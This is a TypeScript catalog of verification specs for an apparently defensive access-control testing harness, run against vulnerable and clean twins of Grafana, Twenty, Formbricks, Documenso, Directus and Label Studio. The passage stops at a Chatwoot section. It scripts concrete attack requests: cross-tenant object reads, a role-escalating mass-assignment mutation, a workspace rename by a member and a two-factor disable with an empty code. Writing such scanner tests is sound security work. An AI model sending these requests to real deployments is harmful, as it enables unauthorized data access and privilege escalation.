/**
 * Oracle Upper-Bound case catalog (defensive QA verifier-ceiling specs, `$0` LLM).
 *
 * Each `UpperBoundCaseSpec` is a neutral, declarative verification spec: which app / variant / oracle family it
 * exercises, which trace mode (`A` exchangeIds, `B` scriptRunId, `C` reproducer, `D` script) the optimal reasoning
 * trace cites, and a deterministic turn-script generator that emits Synth-LLM manifest chain steps
 * (`http_send` / `run_sandbox_script` / `verify_finding`). Generators read ONLY runtime-resolved persona handles,
 * origins, and secret-free farm seed ids — zero credentials, zero raw probe strings. Bodies are plain benign data;
 * the host mints canaries, controls, readbacks, and witness replays itself, and the UNTOUCHED confirmation kernel
 * decides every verdict.
 *
 * `expectedConfirmed` is `true` for vulnerable variants and `false` for clean twins (`0` FP is the bar).
 */
import type { JsonRecord, SynthChainStep } from './synth-llm/types.ts'

export type UpperBoundVariant = 'vuln' | 'clean'
export type UpperBoundProtocol = 'rest' | 'trpc' | 'graphql' | 'next-action'
/** `verify_finding` trace mode: A exchangeIds, B scriptRunId, C reproducer, D script. */
export type UpperBoundTraceMode = 'A' | 'B' | 'C' | 'D'
/** `loopback`: hermetic in-process twin owned by the runner; `farm`: a live warm-farm target (`state/<app>[-clean]`). */
export type UpperBoundTargetKind = 'loopback' | 'farm'

/** Runtime-resolved persona handles (from `personas.json` / the loopback twin), by structural role. */
export interface UpperBoundRoles {
  /** Privileged persona of the first tenant (owns the victim entity). */
  readonly victim: string
  /** Lower-privilege persona of the victim's tenant (`null` when the target seeds none). */
  readonly peer: string | null
  /** Persona of a different tenant. */
  readonly outsider: string
}

export interface UpperBoundRuntime {
  readonly origins: readonly string[]
  readonly roles: UpperBoundRoles
  /** Secret-free farm seed ids (`farm.json` `personaSeed` minus credential blocks); `{}` for loopback. */
  readonly seed: Readonly<Record<string, unknown>>
}

export interface UpperBoundCaseSpec {
  readonly id: string
  readonly app: string
  readonly variant: UpperBoundVariant
  readonly target: UpperBoundTargetKind
  readonly oracleFamily: string
  readonly protocol: UpperBoundProtocol
  readonly mode: UpperBoundTraceMode
  readonly expectedConfirmed: boolean
  readonly summary: string
  /** Endpoint inventory seeded into the run (`[method, pathTemplate]` on the target origin). */
  readonly endpoints: ReadonlyArray<readonly [method: string, pathTemplate: string]>
  /**
   * Persona extra header (`personas.json` `headers`) that IS the credential on this surface (Formbricks management
   * API `x-api-key`, XWiki REST `Authorization` Basic); the runner seeds it as a `header` persona for this case.
   */
  readonly credentialHeader?: string
  /** Deterministic upper-bound turn script (one chain step per model turn). */
  turns(rt: UpperBoundRuntime): readonly SynthChainStep[]
}

/** Trace modes that need a sandbox worker session (`run_sandbox_script` / `ctx.prove.*`). */
export const SANDBOX_TRACE_MODES: ReadonlySet<UpperBoundTraceMode> = new Set(['B', 'D'])

// ---------------------------------------------------------------------------------------------
// Turn-script building blocks (structural; placeholders resolve against observed tool results)
// ---------------------------------------------------------------------------------------------

const JSON_HEADERS = Object.freeze({ 'content-type': 'application/json' })

export interface SendOptions {
  readonly json?: JsonRecord
  readonly headers?: Readonly<Record<string, string>>
  readonly query?: Readonly<Record<string, string>>
  readonly arm?: 'setup' | 'control'
}

/** One `http_send` step on origin 0. */
export function send(
  principalId: string,
  method: string,
  path: string,
  opts: SendOptions = {},
): SynthChainStep {
  const headers = opts.json ? { ...JSON_HEADERS, ...opts.headers } : opts.headers
  return {
    tool: 'http_send',
    args: {
      principalId,
      origin: '<origin:0>',
      method,
      path,
      ...(headers ? { headers: { ...headers } } : {}),
      ...(opts.query ? { query: { ...opts.query } } : {}),
      ...(opts.json ? { body: JSON.stringify(opts.json) } : {}),
      ...(opts.arm ? { arm: opts.arm } : {}),
    },
  }
}

/** `<capture:<step>:<path>>` placeholder (reads the step's JSON / `bodyPreview`). */
export const capture = (step: number, path: string): string => `<capture:${step}:${path}>`
const exchange = (step: number): string => `<exchange:${step}>`

/** Mode A: cite the broker-recorded exchanges of `steps` (victim setup first), `terminal` = attacker probe. */
export function citeExchanges(
  steps: readonly number[],
  terminal: number,
  oracle: string,
  title: string,
  extra: JsonRecord = {},
): SynthChainStep {
  return {
    tool: 'verify_finding',
    args: {
      exchangeIds: steps.map(exchange),
      terminalExchangeId: exchange(terminal),
      oracle,
      title,
      ...extra,
    },
  }
}

export interface ReproducerStep {
  readonly principalId: string
  readonly method: string
  readonly path: string
  readonly json?: JsonRecord
  readonly headers?: Readonly<Record<string, string>>
}

/** Mode C: a self-contained reproducer (`{{stepN.field}}` reads step N's JSON response). */
export function citeReproducer(
  steps: readonly ReproducerStep[],
  oracle: string,
  title: string,
): SynthChainStep {
  return {
    tool: 'verify_finding',
    args: {
      reproducer: steps.map(s => {
        const headers = s.json ? { ...JSON_HEADERS, ...s.headers } : s.headers
        return {
          principalId: s.principalId,
          origin: '<origin:0>',
          method: s.method,
          path: s.path,
          ...(headers ? { headers: { ...headers } } : {}),
          ...(s.json ? { body: JSON.stringify(s.json) } : {}),
        }
      }),
      oracle,
      title,
    },
  }
}

/** Dotted lookup into the secret-free farm seed (`org_a_owner.account_id`); `fallback` when absent. */
export function seedValue(rt: UpperBoundRuntime, path: string, fallback: string): string {
  let cur: unknown = rt.seed
  for (const seg of path.split('.')) {
    if (cur === null || typeof cur !== 'object') return fallback
    cur = (cur as Record<string, unknown>)[seg]
  }
  return typeof cur === 'string' || typeof cur === 'number' ? String(cur) : fallback
}

// ---------------------------------------------------------------------------------------------
// Hermetic loopback cases (driven by `--mode loopback`; the runner owns the vuln + clean twins)
// ---------------------------------------------------------------------------------------------

/** Loopback notes twin surface (same on both variants; only the per-object tenant check differs). */
export const LOOPBACK_NOTES_BASE = '/api/notes'
const LOOPBACK_ENDPOINTS = [
  ['GET', LOOPBACK_NOTES_BASE],
  ['POST', LOOPBACK_NOTES_BASE],
  ['GET', `${LOOPBACK_NOTES_BASE}/:id`],
  ['PATCH', `${LOOPBACK_NOTES_BASE}/:id`],
] as const

const NOTE_DRAFT = Object.freeze({ title: 'Quarterly planning notes', body: 'draft agenda' })

function loopbackReadModeA(rt: UpperBoundRuntime): readonly SynthChainStep[] {
  const { victim, outsider } = rt.roles
  return [
    send(victim, 'POST', LOOPBACK_NOTES_BASE, { json: { ...NOTE_DRAFT }, arm: 'setup' }),
    send('anon', 'GET', `${LOOPBACK_NOTES_BASE}/probe-0`),
    send(outsider, 'GET', `${LOOPBACK_NOTES_BASE}/${capture(0, 'id')}`),
    citeExchanges([0, 1, 2], 2, 'tenancy_canary', 'Outsider-tenant read of a freshly created note'),
  ]
}

function loopbackReadModeC(rt: UpperBoundRuntime): readonly SynthChainStep[] {
  const { victim, outsider } = rt.roles
  return [
    citeReproducer(
      [
        { principalId: victim, method: 'POST', path: LOOPBACK_NOTES_BASE, json: { ...NOTE_DRAFT } },
        { principalId: 'anon', method: 'GET', path: `${LOOPBACK_NOTES_BASE}/probe-0` },
        { principalId: outsider, method: 'GET', path: `${LOOPBACK_NOTES_BASE}/{{step0.id}}` },
      ],
      'tenancy_canary',
      'Outsider-tenant read of a freshly created note (self-contained reproducer)',
    ),
  ]
}

function loopbackCase(
  id: string,
  variant: UpperBoundVariant,
  mode: UpperBoundTraceMode,
  turns: (rt: UpperBoundRuntime) => readonly SynthChainStep[],
): UpperBoundCaseSpec {
  return {
    id: `loopback-${id}-${variant}`,
    app: 'loopback-notes',
    variant,
    target: 'loopback',
    oracleFamily: 'tenancy_canary',
    protocol: 'rest',
    mode,
    expectedConfirmed: variant === 'vuln',
    summary: `Cross-tenant note read (${variant === 'vuln' ? 'missing' : 'enforced'} per-object tenant check)`,
    endpoints: LOOPBACK_ENDPOINTS,
    turns,
  }
}

export const LOOPBACK_CASES: readonly UpperBoundCaseSpec[] = Object.freeze([
  loopbackCase('bola-read-a', 'vuln', 'A', loopbackReadModeA),
  loopbackCase('bola-read-a', 'clean', 'A', loopbackReadModeA),
  loopbackCase('bola-read-c', 'vuln', 'C', loopbackReadModeC),
  loopbackCase('bola-read-c', 'clean', 'C', loopbackReadModeC),
])

// ---------------------------------------------------------------------------------------------
// 16-case warm-farm pilot catalog (8 real-world apps; vuln + clean twins + clean-only controls)
// ---------------------------------------------------------------------------------------------

type FarmFields = Omit<UpperBoundCaseSpec, 'id' | 'variant' | 'target' | 'expectedConfirmed'>

function farmCase(id: string, variant: UpperBoundVariant, fields: FarmFields): UpperBoundCaseSpec {
  return {
    ...fields,
    id: `${id}-${variant}`,
    variant,
    target: 'farm',
    expectedConfirmed: variant === 'vuln',
  }
}

/**
 * A clean-twin-only `0` FP control (`state/<app>-clean`, `expectedConfirmed: false`) for surfaces that are live-verified
 * as enforced on BOTH instances, so no vulnerable-variant expectation is claimed.
 */
const cleanControl = (
  id: `${string}-clean` | `${string}-clean-control`,
  fields: FarmFields,
): UpperBoundCaseSpec => ({ ...farmCase(id, 'clean', fields), id })

/** Same spec on the vulnerable instance and on its clean twin (`state/<app>-clean`). */
const twinPair = (id: string, fields: FarmFields): UpperBoundCaseSpec[] => [
  farmCase(id, 'vuln', fields),
  farmCase(id, 'clean', fields),
]

// ---------------------------------------------------------------------------------------------
// Warm-farm building blocks (calibrated to `foundry/scripts/oss-dogfood/targets/*.sh` seed meta)
// ---------------------------------------------------------------------------------------------

/**
 * A seeded id from the farm's `personaSeed` (the targets' `oss_seed_meta` map: `private_seed_object`,
 * `private_seed_team`, `private_seed_survey`, per-handle blocks), else a capture placeholder from a victim list read.
 */
function seedOrCapture(rt: UpperBoundRuntime, seedPath: string, step: number, path: string) {
  return seedValue(rt, seedPath, capture(step, path))
}

/** Victim lists its collection, victim reads one item (baseline echo), outsider reads the same item (Mode A). */
function ownerBaselineThenOutsider(
  rt: UpperBoundRuntime,
  list: { readonly path: string; readonly query?: Readonly<Record<string, string>> },
  itemPath: string,
  title: string,
  oracle = 'tenancy_canary',
): readonly SynthChainStep[] {
  const { victim, outsider } = rt.roles
  return [
    send(victim, 'GET', list.path, { arm: 'setup', ...(list.query ? { query: list.query } : {}) }),
    send(victim, 'GET', itemPath, { arm: 'setup' }),
    send(outsider, 'GET', itemPath),
    citeExchanges([0, 1, 2], 2, oracle, title),
  ]
}

export type ProveMethod = 'isolation' | 'headerContract'

/**
 * Mode D: a self-contained verify script whose proof calls are ONLY host-settled `ctx.prove.*` RPC ops. `oracle`
 * (optional) pins the verdict oracle explicitly (e.g. `intra_tenant_rbac_bfla` for a same-tenant role boundary).
 */
export function citeProveScript(
  calls: ReadonlyArray<readonly [method: ProveMethod, args: JsonRecord]>,
  title: string,
  oracle?: string,
): SynthChainStep {
  const script = [
    `// kovo upper-bound Mode-D trace: ${title}`,
    'export default async function verify(ctx) {',
    ...calls.map(([m, a]) => `  await ctx.prove.${m}(${JSON.stringify(a)})`),
    `  return ctx.summary({ title: ${JSON.stringify(title)} })`,
    '}',
    '',
  ].join('\n')
  return { tool: 'verify_finding', args: { script, title, ...(oracle ? { oracle } : {}) } }
}

/** `ctx.prove.isolation` args: the victim's own read is the allowed control, the outsider's read is the probe. */
function isolationArgs(rt: UpperBoundRuntime, route: string): JsonRecord {
  const { victim, outsider } = rt.roles
  return {
    route,
    method: 'GET',
    controlPersona: victim,
    probePersona: outsider,
    expectControlDenied: false,
    vulnClass: 'idor',
    actorTenants: { [victim]: 'org-a', [outsider]: 'org-b' },
  }
}

// ---------------------------------------------------------------------------------------------
// Grafana 8.3.4 / 8.3.5 (CVE-2022-21713 Teams API; org = tenant; `grafana_session` cookie personas)
// Live-verified differential: an org-A Viewer (`org_a_member`) reads `/api/teams/:id/members` with 200 on 8.3.4 and
// 403 on 8.3.5, while the org-A admin's read is 200 on both (the cross-org `/api/teams/:id` read is 404 on both).
// ---------------------------------------------------------------------------------------------

const GRAFANA_TEAM_PREFIX = 'kovo-team-org-a'
const GRAFANA_MEMBERS_TITLE = 'Same-org viewer reads team membership list'
const GRAFANA_MEMBERS_ENDPOINTS = [
  ['GET', '/api/teams/search'],
  ['GET', '/api/teams/:teamId/members'],
] as const

/** The victim org's lower-privilege persona (falls back to the outsider when the target seeds no peer). */
const peerOrOutsider = (rt: UpperBoundRuntime): string => rt.roles.peer ?? rt.roles.outsider

const GRAFANA_TEAMS_MEMBERS_RBAC: FarmFields = {
  app: 'grafana',
  oracleFamily: 'intra_tenant_rbac_bfla',
  protocol: 'rest',
  mode: 'A',
  summary: 'Same-org viewer reads the seeded org-A team membership list (Teams API role boundary)',
  endpoints: GRAFANA_MEMBERS_ENDPOINTS,
  turns: rt => {
    const members = `/api/teams/${capture(0, 'teams.0.id')}/members`
    return [
      send(rt.roles.victim, 'GET', '/api/teams/search', {
        query: { query: GRAFANA_TEAM_PREFIX, perpage: '10' },
        arm: 'setup',
      }),
      send(rt.roles.victim, 'GET', members, { arm: 'setup' }),
      send(peerOrOutsider(rt), 'GET', members),
      citeExchanges([0, 1, 2], 2, 'intra_tenant_rbac_bfla', GRAFANA_MEMBERS_TITLE),
    ]
  },
}

const GRAFANA_TEAMS_MEMBERS_PROVE: FarmFields = {
  app: 'grafana',
  oracleFamily: 'intra_tenant_rbac_bfla',
  protocol: 'rest',
  mode: 'D',
  summary:
    'ctx.prove.isolation over the seeded org-A team members (host runs admin control + same-org viewer probe)',
  endpoints: GRAFANA_MEMBERS_ENDPOINTS,
  turns: rt => {
    const { victim } = rt.roles
    const probe = peerOrOutsider(rt)
    return [
      citeProveScript(
        [
          [
            'isolation',
            {
              route: `/api/teams/${seedValue(rt, 'private_seed_team.id', '1')}/members`,
              method: 'GET',
              controlPersona: victim,
              probePersona: probe,
              expectControlDenied: false,
              vulnClass: 'bfla',
              actorTenants: { [victim]: 'org-a', [probe]: 'org-a' },
            },
          ],
        ],
        `${GRAFANA_MEMBERS_TITLE} (host-settled isolation proof)`,
        'intra_tenant_rbac_bfla',
      ),
    ]
  },
}

// ---------------------------------------------------------------------------------------------
// Twenty v2.66 (workspace = tenant; bearer personas; auth/workspace resolvers on /metadata, records on /graphql)
// ---------------------------------------------------------------------------------------------

const TWENTY_GQL = '/graphql'
const TWENTY_METADATA = '/metadata'

/**
 * Twenty's real `ApplicationRegistrationResolver.createApplicationRegistration` (`name` is the only required input;
 * the selection omits `clientSecret`). Creates a FRESH registration owned by the caller's workspace, so the victim
 * anchor is genuinely private to org-A (index 0 of `findManyApplicationRegistrations` is a built-in system app shared
 * by every workspace, rightly rejected as `victim_anchor_unverified`).
 */
const TWENTY_CREATE_APP_REGISTRATION: JsonRecord = {
  query:
    'mutation CreateApp($input: CreateApplicationRegistrationInput!) { createApplicationRegistration(input: $input) ' +
    '{ applicationRegistration { id universalIdentifier name } } }',
  variables: { input: { name: 'kovo-ub-org-a-app-registration' } },
}
/** By-identifier lookup (global resolver; `requireApplicationRegistrationOwnership: false`). */
const twentyAppRegistrationByIdentifier = (universalIdentifier: string): JsonRecord => ({
  query:
    'query { findApplicationRegistrationByUniversalIdentifier(' +
    `universalIdentifier: "${universalIdentifier}") { id universalIdentifier name } }`,
})

const TWENTY_METADATA_ISOLATION: FarmFields = {
  app: 'twenty',
  oracleFamily: 'tenancy_canary',
  protocol: 'graphql',
  mode: 'A',
  summary:
    'Outsider-workspace owner resolves a fresh workspace-A application registration on /metadata',
  endpoints: [['POST', TWENTY_METADATA]],
  turns: rt => {
    const json = twentyAppRegistrationByIdentifier(
      capture(0, 'data.createApplicationRegistration.applicationRegistration.universalIdentifier'),
    )
    return [
      send(rt.roles.victim, 'POST', TWENTY_METADATA, {
        json: TWENTY_CREATE_APP_REGISTRATION,
        arm: 'setup',
      }),
      send(rt.roles.victim, 'POST', TWENTY_METADATA, { json, arm: 'setup' }),
      send(rt.roles.outsider, 'POST', TWENTY_METADATA, { json }),
      citeExchanges(
        [0, 1, 2],
        2,
        'tenancy_canary',
        'Cross-workspace application registration read',
      ),
    ]
  },
}

const TWENTY_GRAPHQL_READ: FarmFields = {
  app: 'twenty',
  oracleFamily: 'tenancy_canary',
  protocol: 'graphql',
  mode: 'A',
  summary: 'Outsider-workspace owner reads the seeded workspace-A company through /graphql',
  endpoints: [['POST', TWENTY_GQL]],
  turns: rt => {
    const company = (id: string) => ({
      query: 'query Co($id: UUID!) { company(filter: { id: { eq: $id } }) { id name } }',
      variables: { id },
    })
    const id = capture(0, 'data.companies.edges.0.node.id')
    return [
      send(rt.roles.victim, 'POST', TWENTY_GQL, {
        json: { query: 'query { companies(first: 5) { edges { node { id name } } } }' },
        arm: 'setup',
      }),
      send(rt.roles.victim, 'POST', TWENTY_GQL, { json: company(id), arm: 'setup' }),
      send(rt.roles.outsider, 'POST', TWENTY_GQL, { json: company(id) }),
      citeExchanges([0, 1, 2], 2, 'tenancy_canary', 'Cross-workspace company read via GraphQL'),
    ]
  },
}

const TWENTY_MASS_ASSIGN: FarmFields = {
  app: 'twenty',
  oracleFamily: 'mass_assignment',
  protocol: 'graphql',
  mode: 'C',
  summary: 'Member update mutation persists a server-owned workspace field',
  endpoints: [['POST', TWENTY_GQL]],
  turns: rt => [
    citeReproducer(
      [
        {
          principalId: rt.roles.peer ?? rt.roles.outsider,
          method: 'POST',
          path: TWENTY_GQL,
          json: {
            query:
              'mutation U($d: WorkspaceMemberUpdateInput!) { updateWorkspaceMember(data: $d) { id } }',
            variables: { d: { locale: 'en', userWorkspaceRole: 'admin' } },
          },
        },
        {
          principalId: rt.roles.peer ?? rt.roles.outsider,
          method: 'POST',
          path: TWENTY_GQL,
          json: { query: 'query { currentWorkspaceMember { id userWorkspaceRole } }' },
        },
      ],
      'mass_assignment',
      'Server-owned role field accepted on a self-service update',
    ),
  ],
}

const TWENTY_FIELD_SCOPE: FarmFields = {
  app: 'twenty',
  oracleFamily: 'field_scope_rls',
  protocol: 'graphql',
  mode: 'A',
  summary: 'Restricted field readable through an alternate GraphQL selection',
  endpoints: [['POST', TWENTY_GQL]],
  turns: rt => [
    send(rt.roles.victim, 'POST', TWENTY_GQL, {
      json: { query: 'mutation { updatePerson(id: "", data: { jobTitle: "Lead" }) { id } }' },
      arm: 'setup',
    }),
    send(rt.roles.victim, 'POST', TWENTY_GQL, {
      json: { query: 'query { people { edges { node { id jobTitle } } } }' },
    }),
    send(rt.roles.peer ?? rt.roles.outsider, 'POST', TWENTY_GQL, {
      json: { query: 'query { search(searchInput: "Lead") { edges { node { record } } } }' },
    }),
    citeExchanges(
      [0, 1, 2],
      2,
      'field_scope_rls',
      'Restricted field visible via alternate read path',
      {
        fieldPath: 'jobTitle',
      },
    ),
  ],
}

const TWENTY_RBAC: FarmFields = {
  app: 'twenty',
  oracleFamily: 'intra_tenant_rbac_bfla',
  protocol: 'graphql',
  mode: 'A',
  summary: 'Member invokes an admin-only workspace mutation',
  endpoints: [['POST', TWENTY_METADATA]],
  turns: rt => {
    const actor = rt.roles.peer ?? rt.roles.outsider
    const read = { query: 'query { currentWorkspace { id displayName } }' }
    return [
      send(rt.roles.victim, 'POST', TWENTY_METADATA, { json: read, arm: 'setup' }),
      send(actor, 'POST', TWENTY_METADATA, {
        json: { query: 'mutation { updateWorkspace(data: { displayName: "Renamed" }) { id } }' },
      }),
      send(rt.roles.victim, 'POST', TWENTY_METADATA, { json: read, arm: 'control' }),
      citeExchanges([0, 1, 2], 1, 'intra_tenant_rbac_bfla', 'Member renames the workspace'),
    ]
  },
}

// ---------------------------------------------------------------------------------------------
// Formbricks 4.9.7 (org = tenant; management API authenticates ONLY via the persona's `x-api-key` header)
// ---------------------------------------------------------------------------------------------

const FB_V1 = '/api/v1/management'
const FB_V2 = '/api/v2/management'
const FB_KEY_HEADER = 'x-api-key'

const FORMBRICKS_SECONDARY_FK: FarmFields = {
  app: 'formbricks',
  oracleFamily: 'tenancy_secondary_fk',
  protocol: 'rest',
  mode: 'A',
  credentialHeader: FB_KEY_HEADER,
  summary:
    'Outsider-org key attaches a response to the seeded org-A survey via a secondary foreign key',
  endpoints: [
    ['GET', `${FB_V1}/surveys`],
    ['GET', `${FB_V1}/surveys/:surveyId`],
    ['POST', `${FB_V1}/responses`],
  ],
  turns: rt => {
    const surveyId = seedOrCapture(rt, 'private_seed_survey.id', 0, 'data.0.id')
    // `ZResponseInput` requires `environmentId` (cuid2); the outsider's key may write ONLY its own environment, so
    // the FK under test is `surveyId` alone. Every farm owner seeds one survey: read the outsider's own env id.
    return [
      send(rt.roles.victim, 'GET', `${FB_V1}/surveys`, { arm: 'setup' }),
      send(rt.roles.victim, 'GET', `${FB_V1}/surveys/${surveyId}`, { arm: 'setup' }),
      send(rt.roles.outsider, 'GET', `${FB_V1}/surveys`),
      send(rt.roles.outsider, 'POST', `${FB_V1}/responses`, {
        json: {
          environmentId: capture(2, 'data.0.environmentId'),
          surveyId,
          finished: false,
          data: {},
        },
      }),
      citeExchanges([0, 1, 3], 3, 'tenancy_secondary_fk', 'Cross-org survey reference accepted', {
        entitySlot: 'surveyId',
      }),
    ]
  },
}

const FORMBRICKS_ACTION_CLASSES: FarmFields = {
  app: 'formbricks',
  oracleFamily: 'tenancy_canary',
  protocol: 'rest',
  mode: 'A',
  credentialHeader: FB_KEY_HEADER,
  summary: 'Outsider-org key reads an org-A environment action class by id',
  endpoints: [
    ['GET', `${FB_V1}/action-classes`],
    ['GET', `${FB_V1}/action-classes/:actionClassId`],
  ],
  turns: rt =>
    ownerBaselineThenOutsider(
      rt,
      { path: `${FB_V1}/action-classes` },
      `${FB_V1}/action-classes/${capture(0, 'data.0.id')}`,
      'Cross-org action class read',
    ),
}

const FORMBRICKS_WEBHOOKS: FarmFields = {
  app: 'formbricks',
  oracleFamily: 'tenancy_canary',
  protocol: 'rest',
  mode: 'A',
  credentialHeader: FB_KEY_HEADER,
  summary: 'Outsider-org key reads an org-A webhook through the v2 management API',
  endpoints: [
    ['GET', `${FB_V2}/webhooks`],
    ['GET', `${FB_V2}/webhooks/:webhookId`],
  ],
  turns: rt =>
    ownerBaselineThenOutsider(
      rt,
      { path: `${FB_V2}/webhooks` },
      `${FB_V2}/webhooks/${capture(0, 'data.0.id')}`,
      'Cross-org webhook read (v2 management API)',
    ),
}

const FORMBRICKS_BASELINE_READ: FarmFields = {
  app: 'formbricks',
  oracleFamily: 'tenancy_canary',
  protocol: 'rest',
  mode: 'A',
  credentialHeader: FB_KEY_HEADER,
  summary: 'Outsider-org key reads the seeded org-A survey by id',
  endpoints: [
    ['GET', `${FB_V1}/surveys`],
    ['GET', `${FB_V1}/surveys/:surveyId`],
  ],
  turns: rt =>
    ownerBaselineThenOutsider(
      rt,
      { path: `${FB_V1}/surveys` },
      `${FB_V1}/surveys/${seedOrCapture(rt, 'private_seed_survey.id', 0, 'data.0.id')}`,
      'Cross-org survey read',
    ),
}

const FORMBRICKS_SERVER_ACTION: FarmFields = {
  app: 'formbricks',
  oracleFamily: 'tenancy_canary',
  protocol: 'next-action',
  mode: 'C',
  summary: 'Outsider invokes a survey server action against a victim-environment survey id',
  endpoints: [
    ['GET', `${FB_V1}/surveys`],
    ['POST', '/environments/:environmentId/surveys/:surveyId/summary'],
  ],
  turns: rt => [
    citeReproducer(
      [
        { principalId: rt.roles.victim, method: 'GET', path: `${FB_V1}/surveys` },
        {
          principalId: rt.roles.outsider,
          method: 'POST',
          path: '/environments/{{step0.data.0.environmentId}}/surveys/{{step0.data.0.id}}/summary',
          headers: { accept: 'text/x-component' },
          json: { surveyId: '{{step0.data.0.id}}' },
        },
      ],
      'tenancy_canary',
      'Cross-environment survey summary via server action',
    ),
  ],
}

// ---------------------------------------------------------------------------------------------
// Documenso v2.22 (personal organisation + team per user; session cookie; tRPC JSON envelopes; non-GET needs Origin)
// ---------------------------------------------------------------------------------------------

const TRPC = '/api/trpc'
/** Documenso's CSRF middleware requires `Origin` == the app origin on every non-GET tRPC call. */
const SAME_ORIGIN = Object.freeze({ origin: '<origin:0>' })
const trpcInput = (json: JsonRecord): Readonly<Record<string, string>> => ({
  input: JSON.stringify({ json }),
})
/**
 * Team-scoped procedures read `ctx.teamId` from `x-team-id` (missing -> `-1` -> team lookup fails, HTTP 400/404).
 * Step `step` must be the persona's `organisation.internal.getOrganisationSession` read (its orgs + teams).
 */
const DOCUMENSO_SESSION = `${TRPC}/organisation.internal.getOrganisationSession`
const documensoTeam = (step: number): Readonly<Record<string, string>> => ({
  'x-team-id': capture(step, 'result.data.json.0.teams.0.id'),
})

const DOCUMENSO_FOLDER_READ: FarmFields = {
  app: 'documenso',
  oracleFamily: 'tenancy_canary',
  protocol: 'trpc',
  mode: 'A',
  summary: 'Outsider lists the seeded org-A folder (breadcrumbs echo it) through a tRPC query',
  endpoints: [
    ['GET', DOCUMENSO_SESSION],
    ['GET', `${TRPC}/folder.getFolders`],
  ],
  turns: rt => {
    // `getFolders` -> `{ folders, breadcrumbs, type }`; with `parentId`, `breadcrumbs[0]` is the parent folder itself.
    const team = documensoTeam(0)
    const parent = trpcInput({
      parentId: capture(1, 'result.data.json.folders.0.id'),
      type: 'DOCUMENT',
    })
    return [
      send(rt.roles.victim, 'GET', DOCUMENSO_SESSION, { arm: 'setup' }),
      send(rt.roles.victim, 'GET', `${TRPC}/folder.getFolders`, {
        query: trpcInput({ type: 'DOCUMENT' }),
        headers: team,
        arm: 'setup',
      }),
      send(rt.roles.victim, 'GET', `${TRPC}/folder.getFolders`, {
        query: parent,
        headers: team,
        arm: 'setup',
      }),
      send(rt.roles.outsider, 'GET', `${TRPC}/folder.getFolders`, { query: parent, headers: team }),
      citeExchanges([1, 2, 3], 3, 'tenancy_canary', 'Cross-organisation folder read via tRPC'),
    ]
  },
}

const DOCUMENSO_TEMPLATE_READ: FarmFields = {
  app: 'documenso',
  oracleFamily: 'tenancy_canary',
  protocol: 'trpc',
  mode: 'A',
  summary: 'Outsider reads an org-A template by id through a tRPC query',
  endpoints: [
    ['GET', DOCUMENSO_SESSION],
    ['GET', `${TRPC}/template.findTemplates`],
    ['GET', `${TRPC}/template.getTemplateById`],
  ],
  turns: rt => {
    const team = documensoTeam(0)
    // `templateId` is `z.number()`: splice the captured id into the envelope unquoted.
    const byId = { input: `{"json":{"templateId":${capture(1, 'result.data.json.data.0.id')}}}` }
    return [
      send(rt.roles.victim, 'GET', DOCUMENSO_SESSION, { arm: 'setup' }),
      send(rt.roles.victim, 'GET', `${TRPC}/template.findTemplates`, {
        query: trpcInput({ page: 1, perPage: 10 }),
        headers: team,
        arm: 'setup',
      }),
      send(rt.roles.victim, 'GET', `${TRPC}/template.getTemplateById`, {
        query: byId,
        headers: team,
        arm: 'setup',
      }),
      send(rt.roles.outsider, 'GET', `${TRPC}/template.getTemplateById`, {
        query: byId,
        headers: team,
      }),
      citeExchanges([1, 2, 3], 3, 'tenancy_canary', 'Cross-organisation template read via tRPC'),
    ]
  },
}

const DOCUMENSO_STEP_UP: FarmFields = {
  app: 'documenso',
  oracleFamily: 'step_up_bypass',
  protocol: 'trpc',
  mode: 'A',
  summary: 'Account second-factor change accepted without the factor check',
  endpoints: [
    ['GET', `${TRPC}/profile.getUser`],
    ['POST', `${TRPC}/twoFactorAuthentication.disable`],
  ],
  turns: rt => [
    send(rt.roles.victim, 'GET', `${TRPC}/profile.getUser`, { arm: 'setup' }),
    send(rt.roles.victim, 'POST', `${TRPC}/twoFactorAuthentication.disable`, {
      json: { json: { totpCode: '' } },
      headers: SAME_ORIGIN,
    }),
    citeExchanges([0, 1], 1, 'step_up_bypass', 'Second-factor change without factor proof', {
      factorField: 'json.totpCode',
      statePath: 'result.data.json.twoFactorEnabled',
    }),
  ],
}

// ---------------------------------------------------------------------------------------------
// Directus 10.4.0 / 10.5.0 (role + item-permission-filter tenancy over `kovo_records`; JWT bearer personas)
// Live-verified: `GET /items/kovo_records` is org-scoped on BOTH instances, so these specs run ONLY as clean-twin
// `0` FP controls (no `expectedConfirmed: true` claim on this surface).
// ---------------------------------------------------------------------------------------------

const DIRECTUS_PROVE: FarmFields = {
  app: 'directus',
  oracleFamily: 'tenancy_canary',
  protocol: 'rest',
  mode: 'D',
  summary:
    'ctx.prove.isolation over the seeded org-A kovo_records item (host owner control + outsider probe)',
  endpoints: [
    ['GET', '/items/:collection'],
    ['GET', '/items/:collection/:id'],
  ],
  turns: rt => {
    const coll = seedValue(rt, 'private_seed_object.collection', 'kovo_records')
    const id = seedValue(rt, 'private_seed_object.id', '1')
    return [
      citeProveScript(
        [['isolation', isolationArgs(rt, `/items/${coll}/${id}`)]],
        'Outsider-role read of a victim-org item (host-settled isolation proof)',
      ),
    ]
  },
}

const DIRECTUS_READ: FarmFields = {
  app: 'directus',
  oracleFamily: 'tenancy_canary',
  protocol: 'rest',
  mode: 'A',
  summary: 'Outsider-role user reads the seeded org-A kovo_records item',
  endpoints: [
    ['GET', '/items/:collection'],
    ['GET', '/items/:collection/:id'],
  ],
  turns: rt => {
    const coll = seedValue(rt, 'private_seed_object.collection', 'kovo_records')
    const id = seedOrCapture(rt, 'private_seed_object.id', 0, 'data.0.id')
    return ownerBaselineThenOutsider(
      rt,
      { path: `/items/${coll}` },
      `/items/${coll}/${id}`,
      'Outsider-role read of a victim-org item',
    )
  },
}

// ---------------------------------------------------------------------------------------------
// Label Studio 1.9.1 / 1.11.0 (organization = tenant; DRF `Authorization: Token` header personas)
// ---------------------------------------------------------------------------------------------

const LABEL_STUDIO_READ: FarmFields = {
  app: 'label-studio',
  oracleFamily: 'tenancy_canary',
  protocol: 'rest',
  mode: 'A',
  summary: 'Outsider-organization user reads the seeded org-A project',
  endpoints: [
    ['GET', '/api/projects'],
    ['GET', '/api/projects/:id'],
  ],
  turns: rt =>
    ownerBaselineThenOutsider(
      rt,
      { path: '/api/projects' },
      `/api/projects/${seedOrCapture(rt, 'private_seed_object.id', 0, 'results.0.id')}`,
      'Outsider-organization read of a victim project',
    ),
}

// ---------------------------------------------------------------------------------------------
// Chatwoot v3.15.0 / v3.16.0 (account = tenant; `api_access_token` header personas)
